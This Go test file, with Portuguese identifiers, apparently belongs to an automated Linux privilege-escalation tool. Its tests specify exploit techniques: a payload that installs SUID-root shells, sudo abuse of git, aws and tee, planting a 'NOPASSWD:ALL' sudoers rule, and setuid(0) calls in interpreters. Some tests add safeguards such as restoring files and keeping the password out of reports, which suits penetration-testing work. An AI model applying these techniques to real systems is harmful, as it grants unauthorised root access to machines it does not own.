package main

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestMD5Crypt(t *testing.T) {
	casos := map[[2]string]string{
		{"password", "salt"}: "$1$salt$qJH7.N4xYta3aEG/dfqo/0",
		{"", "abcd"}:         "$1$abcd$CwbBDotm4UoKv5fATTtzT.",
		{"toolongpasswordfortheblock", "xyz12345"}: "$1$xyz12345$rM0gyyHjaymYbWUNfyYUz.",
	}
	for entrada, querido := range casos {
		if got := md5crypt(entrada[0], entrada[1]); got != querido {
			t.Errorf("md5crypt(%q,%q) = %q, queria %q", entrada[0], entrada[1], got, querido)
		}
	}
}

func TestPayloadPreservaPrivilegio(t *testing.T) {
	e := escaladorDeTeste(t)
	p := e.payload()
	if !strings.HasPrefix(p, "#!/bin/sh -p\n") {
		t.Fatalf("payload não começa com shebang privilegiado:\n%s", p)
	}
	for _, s := range e.shells {
		if !strings.Contains(p, s) {
			t.Errorf("payload não instala a shell em %s", s)
		}
	}
	if !strings.Contains(p, "chmod 4755") || !strings.Contains(p, "chown 0:0") {
		t.Error("payload sem chmod 4755 + chown 0:0 — a shell instalada não seria SUID de root")
	}
}

func TestTabelaExecMencionaOScript(t *testing.T) {
	e := escaladorDeTeste(t)
	for nome, tec := range execPorBin {
		for _, ctx := range []ctxExec{ctxSudo, ctxSuid, ctxCap} {
			passos := tec.args(e, ctx)
			if len(passos) == 0 {
				continue
			}
			if !referenciaOPayload(e, passos) {
				t.Errorf("técnica %q (ctx %d) não referencia o payload nem direta nem por arquivo de apoio", nome, ctx)
			}
		}
	}
}

func TestGitUsaExecPathENaoPager(t *testing.T) {
	e := escaladorDeTeste(t)
	tec, ok := execPorBin["git"]
	if !ok {
		t.Fatal("tabela de execução sem `git`: sudo NOPASSWD sobre git não seria escalado sozinho")
	}
	for _, ctx := range []ctxExec{ctxSudo, ctxSuid} {
		passos := tec.args(e, ctx)
		if len(passos) == 0 {
			t.Fatalf("técnica git não devolveu passos no contexto %d", ctx)
		}
		argv := passos[0].args
		if len(argv) < 2 || !strings.HasPrefix(argv[0], "--exec-path=") {
			t.Fatalf("git não usa --exec-path: %v", argv)
		}
		linha := strings.Join(argv, " ")
		if strings.Contains(linha, "-p help") || strings.Contains(linha, "PAGER") {
			t.Errorf("git caiu na variante do pager, que exige tty: %v", argv)
		}
		dir := strings.TrimPrefix(argv[0], "--exec-path=")
		sub := filepath.Join(dir, "git-"+argv[1])
		b, err := os.ReadFile(sub)
		if err != nil {
			t.Fatalf("subcomando %s não foi criado: %v", sub, err)
		}
		if !strings.Contains(string(b), e.script) {
			t.Errorf("subcomando %s não chama o payload:\n%s", sub, b)
		}
		st, err := os.Stat(sub)
		if err != nil || st.Mode()&0o111 == 0 {
			t.Errorf("subcomando %s não é executável (modo %v)", sub, st.Mode())
		}
	}
	if !tec.suidDireto {
		t.Error("git é execvp puro: deveria valer também em contexto SUID")
	}
}

func TestShellSuidUsaP(t *testing.T) {
	e := escaladorDeTeste(t)
	for _, bin := range []string{"bash", "sh", "dash", "zsh", "ksh", "ash"} {
		passos := execPorBin[bin].args(e, ctxSuid)
		if len(passos) == 0 || passos[0].args[0] != "-p" {
			t.Errorf("%s em contexto SUID sem -p: o shell devolveria o privilégio antes de rodar o payload", bin)
		}
	}
}

func TestCapChamaSetuid(t *testing.T) {
	e := escaladorDeTeste(t)
	casos := map[string]string{
		"python3": "setuid(0)", "perl": "setuid(0)", "ruby": "setuid(0)",
		"node": "setuid(0)", "php": "posix_setuid(0)",
	}
	for bin, querido := range casos {
		passos := execPorBin[bin].args(e, ctxCap)
		if len(passos) == 0 || !strings.Contains(strings.Join(passos[0].args, " "), querido) {
			t.Errorf("%s em contexto cap não chama %s", bin, querido)
		}
	}
}

func TestOrdemDosCandidatos(t *testing.T) {
	e := escaladorDeTeste(t)
	e.c.achados = []Achado{
		{FType: "privesc-cron", Sev: "high", Alvo: "/opt/backup.sh"},
		{FType: "privesc-suid", Sev: "high", Alvo: "/usr/bin/find"},
		{FType: "privesc-writable", Sev: "crit", Alvo: "/etc/passwd"},
		{FType: "privesc-sudo-all", Sev: "crit", Alvo: "ALL"},
	}
	var vetores []string
	for _, c := range e.montarCandidatos() {
		vetores = append(vetores, c.vetor)
	}
	querido := []string{"sudo:ALL", "suid:find", "escrita:/etc/passwd", "cron:/opt/backup.sh"}
	if strings.Join(vetores, ",") != strings.Join(querido, ",") {
		t.Errorf("ordem = %v, queria %v (instantâneo → mexe em /etc → diferido)", vetores, querido)
	}
}

func TestSudoersGravavelNaoViraCandidato(t *testing.T) {
	e := escaladorDeTeste(t)
	for _, alvo := range []string{"/etc/sudoers", "/etc/sudoers.d"} {
		e.c.achados = []Achado{{FType: "privesc-writable", Sev: "crit", Alvo: alvo}}
		if cands := e.montarCandidatos(); len(cands) != 0 {
			t.Errorf("%s virou candidato: %+v", alvo, cands)
		}
	}
}

func TestSuidPorShellNaoViraCandidato(t *testing.T) {
	e := escaladorDeTeste(t)
	e.c.achados = []Achado{
		{FType: "privesc-suid", Sev: "high", Alvo: "/usr/bin/gawk"},
		{FType: "privesc-suid", Sev: "high", Alvo: "/usr/bin/tar"},
	}
	if cands := e.montarCandidatos(); len(cands) != 0 {
		t.Errorf("técnica mediada por shell virou candidato SUID: %+v", cands)
	}
	if len(e.puladosSuid) != 2 {
		t.Errorf("pulados = %v, queria gawk e tar registrados para virar nota", e.puladosSuid)
	}
	e.puladosSuid = nil
	e.c.achados = []Achado{{FType: "privesc-sudo", Sev: "crit", Alvo: "/usr/bin/gawk"}}
	if cands := e.montarCandidatos(); len(cands) == 0 || cands[0].vetor != "sudo:gawk" {
		t.Errorf("gawk devia valer por sudo, veio %+v", cands)
	}
}

func TestInterpretadorSuidUsaExec(t *testing.T) {
	e := escaladorDeTeste(t)
	casos := map[string]string{
		"python3": "os.execv", "perl": "exec ", "ruby": "exec ",
		"php": "pcntl_exec", "node": "execFileSync",
	}
	for bin, querido := range casos {
		passos := execPorBin[bin].args(e, ctxSuid)
		junto := strings.Join(passos[0].args, " ")
		if !strings.Contains(junto, querido) {
			t.Errorf("%s em SUID não usa %s: %q", bin, querido, junto)
		}
		if strings.Contains(junto, "system(") || strings.Contains(junto, "os.system") {
			t.Errorf("%s em SUID passa por shell (%q) — o euid se perde no caminho", bin, junto)
		}
	}
}

func TestVetoresProibidosNuncaViramCandidato(t *testing.T) {
	e := escaladorDeTeste(t)
	e.c.achados = []Achado{
		{FType: "privesc-kernel", Sev: "info", Alvo: "5.4.0"},
		{FType: "privesc-path", Sev: "high", Alvo: "/usr/local/bin"},
		{FType: "privesc-writable", Sev: "crit", Alvo: "/etc/ld.so.preload"},
		{FType: "privesc-group", Sev: "crit", Title: "grupo perigoso: disk", Alvo: "disk"},
		{FType: "privesc-group", Sev: "crit", Title: "grupo perigoso: lxd", Alvo: "lxd"},
		{FType: "privesc-suid-custom", Sev: "med", Alvo: "/opt/estranho"},
		{FType: "privesc-sshkey", Sev: "high", Alvo: "/home/x/.ssh/id_rsa"},
	}
	if cands := e.montarCandidatos(); len(cands) != 0 {
		t.Errorf("vetor proibido virou candidato: %+v", cands)
	}
}

func TestSudoComSenhaNaoViraCandidato(t *testing.T) {
	e := escaladorDeTeste(t)
	e.c.achados = []Achado{{FType: "privesc-sudo", Sev: "high", Alvo: "/usr/bin/find"}}
	if cands := e.montarCandidatos(); len(cands) != 0 {
		t.Errorf("sudo COM senha virou candidato: %+v", cands)
	}
	e.c.achados = []Achado{{FType: "privesc-sudo", Sev: "crit", Alvo: "/usr/bin/find"}}
	cands := e.montarCandidatos()
	if len(cands) != 2 || cands[0].vetor != "sudo:find" || cands[1].vetor != "sudo-escrita:find" {
		t.Errorf("sudo NOPASSWD sobre find devia gerar [sudo:find sudo-escrita:find], veio %+v", cands)
	}
}

func TestSuidSemDonoRootNaoViraCandidato(t *testing.T) {
	e := escaladorDeTeste(t)
	e.c.achados = []Achado{{FType: "privesc-suid", Sev: "med", Alvo: "/usr/bin/find"}}
	if cands := e.montarCandidatos(); len(cands) != 0 {
		t.Errorf("SUID sem dono root virou candidato: %+v", cands)
	}
}

func TestEscritaViraRegraDeSudoers(t *testing.T) {
	e := escaladorDeTeste(t)
	passos := escritaPorBin["tee"](e, e.arquivoSudoers(), e.regraSudoers())
	if len(passos) != 1 || passos[0].stdin == "" {
		t.Fatalf("tee devia escrever pelo stdin, veio %+v", passos)
	}
	if !strings.HasPrefix(passos[0].stdin, "joao ALL=(ALL) NOPASSWD:ALL") {
		t.Errorf("regra de sudoers não nomeia o usuário atual: %q", passos[0].stdin)
	}
	if !strings.HasPrefix(passos[0].args[0], "/etc/sudoers.d/") {
		t.Errorf("destino fora de sudoers.d: %q — mexer no /etc/sudoers principal tranca o sudo se a sintaxe errar", passos[0].args[0])
	}
}

func TestCronSoComEspera(t *testing.T) {
	e := escaladorDeTeste(t)
	e.espera = 0
	e.c.achados = []Achado{{FType: "privesc-cron", Sev: "high", Alvo: "/opt/backup.sh"}}
	if cands := e.montarCandidatos(); len(cands) != 0 {
		t.Errorf("cron virou candidato com espera zero: %+v", cands)
	}
}

func TestEscaparAwk(t *testing.T) {
	got := escaparAwk("a\"b\\c\nd")
	if got != `a\"b\\c\nd` {
		t.Errorf("escaparAwk = %q", got)
	}
}

func referenciaOPayload(e *Escalador, passos []passo) bool {
	for _, p := range passos {
		if strings.Contains(p.stdin, e.script) {
			return true
		}
		for _, a := range p.args {
			if strings.Contains(a, e.script) {
				return true
			}
			for _, campo := range strings.Split(a, "=") {
				if !strings.HasPrefix(campo, e.dir) {
					continue
				}
				if apoioCitaOPayload(e, campo) {
					return true
				}
			}
		}
	}
	return false
}

func apoioCitaOPayload(e *Escalador, caminho string) bool {
	st, err := os.Stat(caminho)
	if err != nil {
		return false
	}
	if !st.IsDir() {
		b, err := os.ReadFile(caminho)
		return err == nil && strings.Contains(string(b), e.script)
	}
	entradas, err := os.ReadDir(caminho)
	if err != nil {
		return false
	}
	for _, ent := range entradas {
		if ent.IsDir() {
			continue
		}
		if b, err := os.ReadFile(filepath.Join(caminho, ent.Name())); err == nil &&
			strings.Contains(string(b), e.script) {
			return true
		}
	}
	return false
}

func escaladorDeTeste(t *testing.T) *Escalador {
	t.Helper()
	c := &coletor{self: ident{user: "joao", uid: 1000, host: "alvo"}}
	e := novoEscalador(c, 120*time.Second)
	if e.script == "" {
		t.Skip("nenhum diretório executável disponível para o teste")
	}
	return e
}

func TestSudoComSenhaSoEscalaComSenhaValidada(t *testing.T) {
	e := escaladorDeTeste(t)
	e.c.achados = []Achado{{FType: "privesc-sudo", Sev: "high", Alvo: "/usr/bin/find"}}
	if cands := e.montarCandidatos(); len(cands) != 0 {
		t.Fatalf("sem senha validada, sudo com senha virou candidato: %+v", cands)
	}
	e.c.senha, e.c.modoSenha = "s3nh4", true
	vetores := map[string]bool{}
	for _, c := range e.montarCandidatos() {
		vetores[c.vetor] = true
	}
	for _, q := range []string{"senha:su-root", "sudo:find", "sudo-escrita:find"} {
		if !vetores[q] {
			t.Errorf("com senha validada faltou o vetor %s (veio %v)", q, vetores)
		}
	}
}

func TestSuRootSoExisteComSenha(t *testing.T) {
	e := escaladorDeTeste(t)
	if cands := e.montarCandidatos(); len(cands) != 0 {
		t.Fatalf("sem senha e sem achado não deveria haver candidato: %+v", cands)
	}
	e.c.senha = "s3nh4"
	cands := e.montarCandidatos()
	if len(cands) != 1 || cands[0].vetor != "senha:su-root" {
		t.Fatalf("queria só senha:su-root, veio %+v", cands)
	}
	if strings.Contains(cands[0].desc, "s3nh4") {
		t.Error("a senha vazou na descrição do vetor, que vai para a trilha e o relatório")
	}
}

func TestAmbienteSoAutomatizaOQueSabeMontar(t *testing.T) {
	casos := map[string]bool{"BASH_ENV": true, "ENV": true, "PYTHONPATH": false,
		"PERL5LIB": false, "RUBYLIB": false, "LD_LIBRARY_PATH": false}
	for v, querido := range casos {
		e := escaladorDeTeste(t)
		e.c.achados = []Achado{{FType: "privesc-sudo-env", Sev: "crit", Alvo: "/opt/run.sh", Var: v}}
		cands := e.montarCandidatos()
		if querido && (len(cands) != 1 || cands[0].vetor != "sudo-env:"+v) {
			t.Errorf("%s devia virar candidato, veio %+v", v, cands)
		}
		if !querido {
			if len(cands) != 0 {
				t.Errorf("%s virou candidato sem saber o módulo do alvo: %+v", v, cands)
			}
			if len(e.puladosEnv) != 1 {
				t.Errorf("%s não foi registrado como pulado — vetor pulado em silêncio parece vetor inexistente", v)
			}
		}
	}
}

func TestSudoEscrevivelRestauraOArquivo(t *testing.T) {
	e := escaladorDeTeste(t)
	alvo := filepath.Join(t.TempDir(), "backup.sh")
	original := "#!/bin/sh\necho backup\n"
	if err := os.WriteFile(alvo, []byte(original), 0o775); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(alvo, 0o775); err != nil {
		t.Fatal(err)
	}
	e.viaSudoEscrevivel(alvo)
	depois, err := os.ReadFile(alvo)
	if err != nil {
		t.Fatal(err)
	}
	if string(depois) != original {
		t.Errorf("arquivo do alvo não voltou ao original:\n%q", string(depois))
	}
	st, err := os.Stat(alvo)
	if err != nil || st.Mode().Perm() != 0o775 {
		t.Errorf("permissão do arquivo mudou: %v", st.Mode().Perm())
	}
}

func TestOrdemComVetoresNovos(t *testing.T) {
	e := escaladorDeTeste(t)
	e.c.senha, e.c.modoSenha = "s3nh4", true
	e.c.achados = []Achado{
		{FType: "privesc-cron", Sev: "high", Alvo: "/opt/backup.sh"},
		{FType: "privesc-sudo-escrevivel", Sev: "crit", Alvo: "/opt/run.sh"},
		{FType: "privesc-suid", Sev: "high", Alvo: "/usr/bin/find"},
		{FType: "privesc-sudo-env", Sev: "crit", Alvo: "/opt/run.sh", Var: "BASH_ENV"},
		{FType: "privesc-writable", Sev: "crit", Alvo: "/etc/passwd"},
		{FType: "privesc-sudo-all", Sev: "crit", Alvo: "ALL"},
	}
	var vetores []string
	for _, c := range e.montarCandidatos() {
		vetores = append(vetores, c.vetor)
	}
	querido := []string{"sudo:ALL", "senha:su-root", "sudo-env:BASH_ENV", "suid:find",
		"sudo-escrevivel:run.sh", "escrita:/etc/passwd", "cron:/opt/backup.sh"}
	if strings.Join(vetores, ",") != strings.Join(querido, ",") {
		t.Errorf("ordem = %v,\nqueria    %v", vetores, querido)
	}
}

func TestAwsUsaCredentialProcess(t *testing.T) {
	e := escaladorDeTeste(t)
	tec, ok := execPorBin["aws"]
	if !ok {
		t.Fatal("tabela de execução sem `aws`: sudo NOPASSWD sobre aws não seria escalado sozinho")
	}
	passos := tec.args(e, ctxSudo)
	if len(passos) != 2 {
		t.Fatalf("esperava 2 passos (configure + comando que resolve credencial), veio %d", len(passos))
	}
	linha := ""
	for _, p := range passos {
		linha += strings.Join(p.args, " ") + " | "
	}
	if strings.Contains(linha, "help") || strings.Contains(linha, "PAGER") {
		t.Errorf("aws caiu na variante do paginador, que exige tty: %s", linha)
	}
	if strings.Contains(linha, "plugins.") {
		t.Errorf("aws caiu na variante de [plugins], que bricka o binário: %s", linha)
	}
	if !strings.Contains(linha, "credential_process") {
		t.Errorf("aws não configura credential_process: %s", linha)
	}
	w := passos[0].args[len(passos[0].args)-1]
	b, err := os.ReadFile(w)
	if err != nil {
		t.Fatalf("wrapper %s não foi criado: %v", w, err)
	}
	if !strings.Contains(string(b), e.script) {
		t.Errorf("o wrapper não chama o payload:\n%s", b)
	}
	if !strings.Contains(string(b), "AccessKeyId") {
		t.Error("o wrapper não imprime JSON de credencial")
	}
	if !strings.HasPrefix(string(b), "#!/bin/sh -p") {
		t.Error("o wrapper precisa do shebang privilegiado")
	}
	st, err := os.Stat(w)
	if err != nil || st.Mode()&0o111 == 0 {
		t.Errorf("wrapper %s não é executável", w)
	}
	if !strings.Contains(strings.Join(passos[1].args, " "), "--profile") {
		t.Errorf("o segundo passo não usa o perfil criado: %v", passos[1].args)
	}
	if p := tec.args(e, ctxSuid); len(p) != 0 {
		t.Error("aws não deveria propor passos fora do sudo")
	}
}
